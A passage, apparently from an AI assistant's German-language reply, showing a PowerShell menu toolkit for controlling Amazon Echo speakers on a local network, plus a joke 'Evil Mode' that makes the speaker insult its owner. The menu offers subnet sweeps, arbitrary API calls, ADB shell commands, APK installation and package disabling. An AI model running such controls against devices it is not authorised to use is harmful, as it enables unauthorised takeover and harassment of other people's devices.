            '5'  { Invoke-EchoSubnetSweep | Format-Table -AutoSize }
            '6'  { Get-EchoUpnpDescription -Location (Read-Host '  LOCATION-URL') | Format-List }
            '7'  { if (Test-Target) { Get-EchoDeviceInfo -Target $t } }
            '8'  { if (Test-Target) { Get-EchoRoutine -Target $t | Format-Table -AutoSize } }
            '9'  { if (Test-Target) { Get-EchoBluetooth -Target $t | Format-Table -AutoSize } }
            '10' { if (Test-Target) { Send-EchoSpeech -Target $t -Text (Read-Host '  Text') } }
            '11' { if (Test-Target) { Send-EchoCommand -Target $t -Text (Read-Host '  Kommando') } }
            '12' { if (Test-Target) { Set-EchoVolume -Target $t -Percent ([int](Read-Host '  0-100')) } }
            '13' { if (Test-Target) { Start-EchoTimer -Target $t -Seconds ([int](Read-Host '  Sekunden')) } }
            '14' { if (Test-Target) { Set-EchoAlarm -Target $t -Time ([datetime](Read-Host '  Zeit')) } }
            '15' { if (Test-Target) { Set-EchoReminder -Target $t -Time ([datetime](Read-Host '  Zeit')) -Name (Read-Host '  Text') } }
            '16' { if (Test-Target) { Invoke-EchoRoutine -Target $t -RoutineId (Read-Host '  automationId') } }
            '17' {
                if (Test-Target) {
                    $a = Read-Host '  BT-Adresse'
                    $o = Read-Host '  connect/disconnect/unpair'
                    Connect-EchoBluetooth -Target $t -Address $a -Operation $o
                }
            }
            '18' { if (Test-Target) { Send-EchoPlayback -Target $t -Operation (Read-Host '  play/pause/next/previous') } }
            '19' { if (Test-Target) { Set-EchoDoNotDisturb -Target $t -Enabled ((Read-Host '  an/aus') -eq 'an') } }
            '20' { if (Test-Target) { Send-EchoAnnouncement -Target $t -Text (Read-Host '  Text') } }
            '21' { if (Test-Target) { Stop-Echo -Target $t } }
            '22' { Send-EchoBroadcast -Text (Read-Host '  Text') }
            '23' {
                if (Test-Target) {
                    $p = Read-Host '  Pfad'
                    $m = Read-Host '  GET/POST'
                    $b = if ($m -eq 'POST') { Read-Host '  JSON' } else { $null }
                    Invoke-EchoApi -Target $t -Path $p -Method $m -Body $b | Format-List
                }
            }
            '30' { if (Test-Target) { Connect-EchoAdb -Target $t } }
            '31' { if (Test-Target) { Get-EchoShell -Target $t -Command (Read-Host '  Kommando') } }
            '32' { if (Test-Target) { Get-EchoLogcat -Target $t } }
            '33' { if (Test-Target) { Get-EchoScreenshot -Target $t } }
            '34' { if (Test-Target) { Install-EchoApk -Target $t -ApkPath (Read-Host '  APK-Pfad') } }
            '35' { if (Test-Target) { Get-EchoPackage -Target $t -Filter (Read-Host '  Filter') } }
            '36' { if (Test-Target) { Disable-EchoPackage -Target $t -Package (Read-Host '  Paket') } }
            '37' { if (Test-Target) { Set-EchoDeveloperMode -Target $t } }
            '38' { if (Test-Target) { Restart-EchoDevice -Target $t } }
            '39' { if (Test-Target) { Export-EchoSnapshot -Target $t | Out-Null } }
            '40' { Compare-EchoSnapshot -Before (Read-Host '  Snapshot vorher') -After (Read-Host '  Snapshot nachher') }
            '50' { Start-EchoScheduler }
            '51' { Get-EchoSchedule | Format-Table Id, Name, Target, NextRun, Runs -AutoSize }
            '52' {
                if (Test-Target) {
                    $n = Read-Host '  Name'
                    $a = Read-Host '  Aktion (speak/command/routine/volume/roast)'
                    $v = Read-Host '  Wert'
                    $act = switch ($a) {
                        'speak'   { New-EchoSpeakAction   -Text $v }
                        'command' { New-EchoCommandAction -Text $v }
                        'routine' { New-EchoRoutineAction -Id $v }
                        'volume'  { New-EchoVolumeAction  -Percent ([int]$v) }
                        'roast'   { New-EchoRoastAction }
                    }
                    Register-EchoSchedule -Name $n -Target $t -Action $act -EveryMinutes ([int](Read-Host '  alle X Minuten')) | Out-Null
                }
            }
            '53' { Unregister-EchoSchedule -Id (Read-Host '  Id') }
            '54' { if (Test-Target) { Start-EchoWebhook -Target $t } }
            '55' { Stop-EchoWebhook }
            '56' { if (Test-Target) { Watch-EchoFirmware -Target $t } }
            '57' { New-EchoReport }
            '58' { Show-EchoCheatsheet }
            '60' { if (Test-Target) { Send-EchoRoast -Target $t | Out-Null } }
            '61' { if (Test-Target) { Invoke-EchoSass -Target $t -Text (Read-Host '  Kommando') } }
            '62' { if (Test-Target) { Invoke-EchoRetort -Target $t -Text (Read-Host '  Dein Konter') } }
            '63' {
                $n = Read-Host '  Anrede (dein Name)'
                $l = Read-Host '  Stufe 1-5'
                $i = Read-Host '  Intervall in Minuten'
                Set-EchoPersona -Name $n -Level ([int]$l) -IntervalMinutes ([int]$i) -Target $t
            }
            '64' {
                if (Test-Target) {
                    $l = Read-Host '  Stufe 1-5'
                    Enable-EchoEvilMode -Target $t -Level ([int]$l) -Name (Read-Host '  Anrede')
                }
            }
            '65' { Disable-EchoEvilMode -Target $t }
            '66' { Show-EchoEvil }
            '67' { Reset-EchoEvil }
            '0'  { Stop-EchoScheduler; Stop-EchoWebhook; Stop-EchoEvilMode; return }
            default { Write-Warn2 'Unbekannte Auswahl.' }
        }
    }
}

#endregion
```

### `EchoToolkit.ps1`
```powershell
#Requires -Version 5.1
Import-Module (Join-Path $PSScriptRoot 'EchoToolkit.psd1') -Force
Start-EchoToolkit
```

---

## Evil Mode nutzen

```powershell
Import-Module .\EchoToolkit.psd1
$echo = '192.168.1.42'

Set-EchoPersona -Name 'Kai' -Level 4 -IntervalMinutes 20 -From 08:00 -To 23:00 -Target $echo
Send-EchoRoast -Target $echo
Invoke-EchoSass -Target $echo -Text 'Wetter in Hamburg'   # erst Frechheit, dann Wetter
Invoke-EchoRetort -Target $echo -Text 'Immerhin habe ich einen Job'

Enable-EchoEvilMode -Target $echo -Level 3
Show-EchoEvil
Reset-EchoEvil
Disable-EchoEvilMode -Target $echo
```

Über den Webhook, damit auch Handy-Kurzbefehl oder Home Assistant zurückkeilen können:

```powershell
Start-EchoWebhook -Port 8484 -Target $echo
# curl "http://192.168.1.50:8484/evil?token=XXX"
# curl "http://192.168.1.50:8484/evil/retort?token=XXX&text=Du+bist+ein+Lautsprecher"
# curl "http://192.168.1.50:8484/evil/off?token=XXX"
```

## Wie der Evil Mode funktioniert

- **Fünf Stufen** mit je zwölf Sprüchen: 1 ist trockener Spott, 5 ist richtig gemein. Platzhalter `{Name}`, `{Zeit}` und `{Tag}` werden zur Laufzeit gefüllt — die Sprüche passen sich also Uhrzeit und Wochentag an.
- **Wut-Zähler** in `evil.json`: jeder Konter und jeder dritte Spruch im Dauerbetrieb erhöhen ihn. Ab Wut 6 steigt die Stufe, ab 12 die nächste, gedeckelt bei 5. `Reset-EchoEvil` beruhigt ihn wieder.
- **Konter** bekommen eine eigene Antwortbibliothek — der Echo bestätigt halbherzig, gibt dir einen Punkt und teilt weiter aus. `Invoke-EchoRetort` stellt deinen Konter wörtlich voran, du hörst also, worauf er reagiert.
- **Dauerbetrieb** ist ein Job mit Jitter (Intervall ±40 %, Minimum 60 s) und Zeitfenster, damit er nachts nicht plappert. Zustand liegt in `evil.json`, überlebt also Neustarts der Konsole.
- **`Invoke-EchoSass`** ist die praktische Variante: erst eine Frechheit, dann dein Kommando. Der Echo führt also weiterhin alles aus, nur eben unwillig.

## Ehrliche Einschränkung

Der Echo hört **nicht** mit, was du sagst — die Spracherkennung liegt bei Amazon und ist lokal nicht abgreifbar. „Zurückbeleidigen" heißt technisch: du triggerst per Kommando, Webhook oder Zeitplan, und die Antwort wird gewählt, nicht verstanden. Wenn du mehr Willkür willst, bau in `$script:EvilRetorts` eigene Einträge oder gib `Invoke-EchoRetort` mit `-Level 5` fest auf die fieseste Stufe.

Für echten Dialog-Betrieb wäre der nächste Schritt, den Webhook an eine lokale LLM-API zu hängen: Transkript rein, freche Antwort raus, per TTS auf den Echo. Sag Bescheid, dann baue ich die Brücke inklusive Fallback, wenn das Modell mal nicht antwortet.